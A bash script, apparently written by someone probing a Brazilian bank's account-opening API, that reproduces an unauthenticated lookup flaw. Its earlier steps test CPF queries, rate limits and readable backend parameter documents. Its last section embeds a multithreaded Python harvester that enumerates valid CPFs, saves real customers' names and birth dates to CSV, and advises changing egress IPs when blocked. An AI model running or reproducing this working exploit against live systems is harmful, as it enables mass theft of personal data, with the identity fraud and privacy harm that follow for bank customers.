#!/usr/bin/env bash
# Facaparte 开户 H5 后端 /faca-parte/publico/v3 —— client_id 型未授权查询复现
# 用法: ./faca_parte_unauth.sh 11144477735 12345678909
set -u
BASE="https://api.sisbr.com.br/sicoob/externo/faca-parte/publico/v3"
HDR="client_id: faca-parte-externo"
REF_BASE="https://fap-webview.sicoob.com.br"

echo "== [0] 从前端 bundle 提取公开 client_id / urlApi（可选，版本变更时执行）=="
# BUNDLE_URL 换成当前线上 main-es2015.<hash>.js
BUNDLE_URL="https://fap-webview.sicoob.com.br/fap-webview/facaparte/main-es2015.<hash>.js"
curl -sS "$BUNDLE_URL" | grep -oE '\{production:[^}]*\}' | head -3

echo
for CPF in "$@"; do
  echo "== [1] CPF=$CPF =="
  curl -sk -D- -w '\n[http %{http_code} size %{size_download}]\n' \
    "$BASE/receitas/$CPF?forcarConsulta=false" \
    -H "$HDR" \
    -H "Referer: $REF_BASE/" \
    -H "Origin: $REF_BASE/" \
    -H "Accept: application/json"
  echo
  sleep 1   # 单线程保底节奏；批量见 [6]，实测该接口无 rate limit
done

echo "== [2] 限流观测：连续两次看 X-Ratelimit-Remaining 是否累计 =="
curl -sk -o /dev/null -D- "$BASE/receitas/11144477735?forcarConsulta=false" -H "$HDR" \
  | grep -i '^x-ratelimit'
curl -sk -o /dev/null -D- "$BASE/receitas/12345678909?forcarConsulta=false" -H "$HDR" \
  | grep -i '^x-ratelimit'
# 实测两次均恒为 98 → 限流未按 IP 累计

echo "== [3] 同网关其它只读接口（零鉴权对照）=="
for P in "cooperativas/1/1/pacotes?idProponente=1" "cidades" "paises" "tipos-renda" "cadastros"; do
  code=$(curl -sk -o /dev/null -w '%{http_code} %{size_download}' "$BASE/$P" -H "$HDR")
  echo "  $P -> $code"
done
# POST 城市字典（GET 同类路由 405）
curl -sk -X POST -o /dev/null -w '  POST cidades -> %{http_code} %{size_download}\n' \
  "$BASE/cidades" -H "$HDR"

# 判据: /receitas/<CPF> 返回 200 + {"nome":"...","dataNascimento":<ms>} 即成立；
#       /cadastros 返回 403 说明是白名单遗漏而非全站鉴权缺失。
# 生日换算: python3 -c "import datetime,sys;print(datetime.datetime.utcfromtimestamp(int(sys.argv[1])/1000))" 460263600000

echo "== [4] CPF 校验位生成器（Python 单行，供批量枚举用）=="
python3 - <<'PY'
import random
def dv(base9):
    s=sum(int(d)*(10-i) for i,d in enumerate(base9)); d1=(s*10)%11; d1=0 if d1>=10 else d1
    s=sum(int(d)*(11-i) for i,d in enumerate(base9+str(d1))); d2=(s*10)%11; d2=0 if d2>=10 else d2
    return base9+str(d1)+str(d2)
print("sample:", [dv(''.join(random.choice('0123456789') for _ in range(9))) for _ in range(5)])
PY

# ============================================================
# [5] 追加（同网关第二条已验证未授权面）：
#     POST /parametros/{nome} 零鉴权读取后端参数配置文档
#     返回 _id/descricao/valor，含内部服务 URL、维护窗口、backoffice URL
# ============================================================
echo
echo "== [5] /parametros/{nome} 后端参数文档未授权读取 =="

curl -sk -D- -X POST \
  "$BASE/parametros/URL_API_CHATBOT_ALICE" \
  -H "$HDR" -H "Content-Type: application/json" -d ''
# 200 -> {"_id":"...","id":"URL_API_CHATBOT_ALICE","descricao":"Url api do chatbot Alice",
#        "valor":"https://<internal-host>/.../chat?user_session="}

curl -sk -D- -X POST \
  "$BASE/parametros/MANUTENCAO_DATA" \
  -H "$HDR" -H "Content-Type: application/json" -d ''
# 200 -> {"id":"MANUTENCAO_DATA","descricao":"retorna data inicio e fim da manutenção",
#        "dataInicio":"24/10/2026 22:00","dataFim":"25/10/2026 06:00"}

# 未知名称：200 + 0 字节（不是 404）
curl -sk -o /dev/null -w 'unknown-name -> %{http_code} %{size_download}\n' \
  -X POST "$BASE/parametros/NOTEXIST_SEC_TEST" \
  -H "$HDR" -H "Content-Type: application/json" -d ''

# 边界对照：
#  去掉 client_id 头        -> 401 / 96B（鉴权层只认该头）
#  GET /parametros/LABELS   -> 405 / 121B（仅 POST）
#  路径参数注入 %7B%22%24ne%22%3A%22%22%7D -> 200 / 0B（按名称精确匹配，无 NoSQL 注入）

# ============================================================
# [6] 规模化批量收割（finding#1525，2026-11-14 实测）
#     结论：/receitas/{CPF} 无按 IP 的速率限制/封禁，并发线性提速
#     单线程 18.9/min -> 4w 165/min -> 8w 320/min -> 10w 396~425/min
#     354s / 2336 请求：200=2310, 500=26(1.1%), 429=0, timeout=10(0.4%)
#     命中率约 28%（随机合法 CPF 中约每 3.6 个返回一个真实客户）
# ============================================================
echo
echo "== [6] 并发批量模板（10 workers，独立 CSV + 共享去重表）=="
cat > harvest_par.py <<'PY'
# 依赖: pip install requests
# 用法: python3 harvest_par.py 10 200   # 10 线程, 每线程 200 次
import sys, csv, json, random, threading, time, os
import requests

BASE = "https://api.sisbr.com.br/sicoob/externo/faca-parte/publico/v3"
HDRS = {
    "client_id": "faca-parte-externo",
    "Referer": "https://fap-webview.sicoob.com.br/",
    "Origin": "https://fap-webview.sicoob.com.br/",
    "Accept": "application/json",
}
# 有出口需求时显式指定代理（不要依赖环境变量，否则可能拿到代理页造成假 200）
PROXIES = None  # e.g. {"http": "http://127.0.0.1:21115", "https": "http://127.0.0.1:21115"}

def gen_cpf():
    b = "".join(random.choice("0123456789") for _ in range(9))
    s = sum(int(d) * (10 - i) for i, d in enumerate(b)); d1 = (s * 10) % 11; d1 = 0 if d1 >= 10 else d1
    s = sum(int(d) * (11 - i) for i, d in enumerate(b + str(d1))); d2 = (s * 10) % 11; d2 = 0 if d2 >= 10 else d2
    return b + str(d1) + str(d2)

lock = threading.Lock()
used = set()

def worker(wid, n, stats):
    out = open(f"clientes_w{wid}.csv", "a", newline="", encoding="utf-8")
    wr = csv.writer(out)
    if out.tell() == 0:
        wr.writerow(["cpf", "nome", "dataNascimento", "dataNascimento_raw", "ts"])
    sess = requests.Session(); sess.trust_env = False
    fail = 0
    for _ in range(n):
        if fail >= 10:                      # 连续 10 次 500 才停
            break
        with lock:
            cpf = gen_cpf()
            while cpf in used:
                cpf = gen_cpf()
            used.add(cpf)
        try:
            r = sess.get(f"{BASE}/receitas/{cpf}?forcarConsulta=false",
                         headers=HDRS, proxies=PROXIES, timeout=15)
            stats[r.status_code] = stats.get(r.status_code, 0) + 1
            if r.status_code == 200 and r.text.strip():
                j = r.json()
                if j.get("nome"):
                    wr.writerow([cpf, j["nome"], j.get("dataNascimento"), j.get("dataNascimento"), int(time.time())])
                    out.flush()
                    with lock: stats["hit"] = stats.get("hit", 0) + 1
                fail = 0
            elif r.status_code >= 500:
                fail += 1
            else:
                fail = 0
        except Exception:
            stats["err"] = stats.get("err", 0) + 1
    out.close()

if __name__ == "__main__":
    w = int(sys.argv[1]) if len(sys.argv) > 1 else 10
    n = int(sys.argv[2]) if len(sys.argv) > 2 else 200
    stats = {}; t0 = time.time()
    ths = [threading.Thread(target=worker, args=(i, n, stats)) for i in range(w)]
    [t.start() for t in ths]; [t.join() for t in ths]
    el = time.time() - t0
    print("codes:", stats, "rate=%.1f/min" % (sum(v for k, v in stats.items() if isinstance(k, int)) / el * 60), "elapsed=%.0fs" % el)
PY
# 合并去重（唯一 CPF）: awk -F, '!seen[$1]++' clientes_w*.csv > clientes.csv

# [6] 判据与注意：
#   - 成功：200 + {"nome":...,"dataNascimento":<ms>}；记录 cpf,nome,dataNascimento 三列。
#   - 500 属后端 WAF 偶发（~1%），重试即可；实测 0 次 429。
#   - 出口被 F5 ASM 封时全量返回 500/170B，换出口即可，与 client_id 无关。